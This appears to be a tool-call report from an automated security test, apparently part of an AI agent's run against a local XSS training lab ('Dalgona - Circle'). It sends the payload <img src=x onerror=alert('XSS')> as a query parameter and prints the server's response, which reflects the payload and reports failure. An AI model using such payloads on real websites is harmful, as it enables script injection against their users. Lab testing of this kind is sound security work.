# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: test_img_onerror_xss
- **Call ID**: 3JCuIUfgXRXqA0DKEWn3iOBmgZh

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=<img src=x onerror=alert('XSS')>
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32847/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32847/page)
[info] request packet (228 bytes):
GET /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32847
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32847 is open
[info] dns: 94ns, connect: 309.306µs, server: 194.24933ms, total: 196.302984ms
[info] response: HTTP/1.0 200 OK (body size: 927)
[info] response packet [size:1082] saved to /home/djx/yakit-projects/temp/http-response-1602302365.txt
[info] response packet (1082 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 01:41:32 GMT
Content-Length: 927


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<img src=x onerror=alert('XSS')>">
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
